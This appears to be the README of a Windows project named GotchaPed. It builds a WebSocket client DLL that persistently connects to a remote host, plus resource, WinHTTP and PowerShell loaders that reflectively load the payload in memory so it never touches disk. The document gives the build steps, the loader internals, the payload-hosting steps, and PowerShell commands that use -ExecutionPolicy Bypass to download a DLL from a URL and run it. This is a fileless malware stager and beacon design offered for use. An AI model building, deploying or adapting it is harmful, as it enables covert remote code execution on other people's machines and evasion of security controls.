# GotchaPed

Windows-only project that builds a WebSocket client DLL and multiple loaders that execute it in memory. The payload never touches disk when loaded from a network.

## Overview

| Component | Description |
|-----------|-------------|
| **client.dll** | WebSocket client (libwebsockets) connecting to `asdasd.com:443` over WSS. Runs in a background thread. |
| **loader** | EXE with embedded DLL. Loads payload from resource, maps it in memory, runs it. |
| **loader_download** | EXE that fetches the DLL from a URL (WinHTTP) and runs it in memory. |
| **loader_download.ps1** | PowerShell script using built-in .NET (WebClient + P/Invoke). No compilation. |
| **memorymodule** | PE loader library. Maps a DLL from a byte buffer, applies relocations and imports, calls DllMain. |

## Project Structure

```
├── app.c              # Main source: DLL payload + resource-based loader
├── memorymodule.c     # In-memory PE/DLL loader
├── memorymodule.h     # MemoryModule API
├── loader_download.c  # Network loader (WinHTTP)
├── loader_download.ps1# PowerShell loader (no build)
├── loader_download.cmd# Batch launcher for .ps1
├── CMakeLists.txt     # Build config
└── client.dll         # Output payload (after build)
```

## Build (Windows)

Requires: CMake 3.10+, Visual Studio or MinGW, libwebsockets.

```cmd
cmake -B build -S .
cmake --build build
```

Produces:

- `client.dll` (in project root, copied from build)
- `loader.exe` (embeds client.dll in resources)
- `loader_download.exe`

## Usage

### Resource loader

Runs the embedded DLL. No network, no disk access for the payload.

```cmd
loader.exe
```

### Network loader (EXE)

Downloads the DLL and runs it in memory. Default URL: `https://asdasd.com/client.dll`.

```cmd
loader_download.exe
loader_download.exe https://yourserver.com/client.dll
```

### Network loader (PowerShell)

No compilation. Uses built-in PowerShell and .NET.

```cmd
loader_download.cmd
loader_download.cmd https://yourserver.com/client.dll
```

Or directly:

```powershell
powershell -ExecutionPolicy Bypass -File loader_download.ps1
powershell -ExecutionPolicy Bypass -File loader_download.ps1 "https://example.com/payload.dll"
```

## Implementation

### Payload (client.dll)

- `DllMain` starts a background thread.
- Thread creates libwebsockets context, connects to `TARGET_HOST:TARGET_PORT` over WSS.
- On disconnect, reconnects with a short delay.
- Config: `TARGET_HOST`, `TARGET_PORT`, `TARGET_PATH` in `app.c`.

### MemoryModule

Loads a PE/DLL from raw bytes without `LoadLibrary`:

1. Allocate memory (`VirtualAlloc`).
2. Copy headers and sections.
3. Apply base relocations.
4. Resolve imports (`LoadLibraryA` / `GetProcAddress`).
5. Set section protections (`VirtualProtect`).
6. Call `DllMain` with `DLL_PROCESS_ATTACH`.

API:

```c
HMEMORYMODULE MemoryLoadLibrary(const void *data, size_t size);
void MemoryFreeLibrary(HMEMORYMODULE module);
```

### Resource loader (loader.exe)

1. Load resource ID 101 (RCDATA) containing client.dll.
2. `MemoryLoadLibrary(resource_ptr, size)`.
3. `Sleep(INFINITE)` to keep the process alive.
4. `MemoryFreeLibrary` on exit (not reached while sleeping).

### Network loader (loader_download.exe)

1. Parse URL with `WinHttpCrackUrl`.
2. `WinHttpOpen` → `WinHttpConnect` → `WinHttpOpenRequest`.
3. `WinHttpSendRequest` / `WinHttpReceiveResponse`.
4. Read response body into a buffer.
5. `MemoryLoadLibrary(buffer, size)`.
6. `Sleep(INFINITE)`.

### PowerShell loader (loader_download.ps1)

1. Download bytes via `System.Net.WebClient.DownloadData`.
2. `Add-Type` compiles embedded C# that:
   - Calls `VirtualAlloc`, `LoadLibraryA`, `GetProcAddress`, `VirtualProtect` via P/Invoke.
   - Performs PE mapping (sections, relocations, imports, DllMain).
3. Invoke `[M]::Load($bytes)`.
4. `[Threading.Thread]::Sleep([Int32]::MaxValue)` to keep process alive.

## Dependencies at Runtime

The in-memory DLL resolves imports with `LoadLibraryA`. Ensure these are on the search path (same directory as the loader or in `PATH`):

- `libwebsockets.dll`
- OpenSSL DLLs (e.g. `libssl.dll`, `libcrypto.dll`)

Place them next to `loader.exe`, `loader_download.exe`, or `loader_download.ps1` (working directory).

## Configuration

Edit `app.c`:

```c
#define TARGET_HOST "asdasd.com"
#define TARGET_PORT 443
#define TARGET_PATH "/"
```

Rebuild `client_dll` and any loader that uses it.

## Hosting the Payload

Serve `client.dll` over HTTPS. The network loaders fetch it with GET. Example:

```bash
# Simple HTTP server (Python)
python -m http.server 443 --bind 0.0.0.0
# Or use a proper HTTPS server
```

## Requirements

- Windows (7+ for PowerShell loader)
- PowerShell (for .ps1 loader)
- libwebsockets + OpenSSL (for client.dll at runtime)
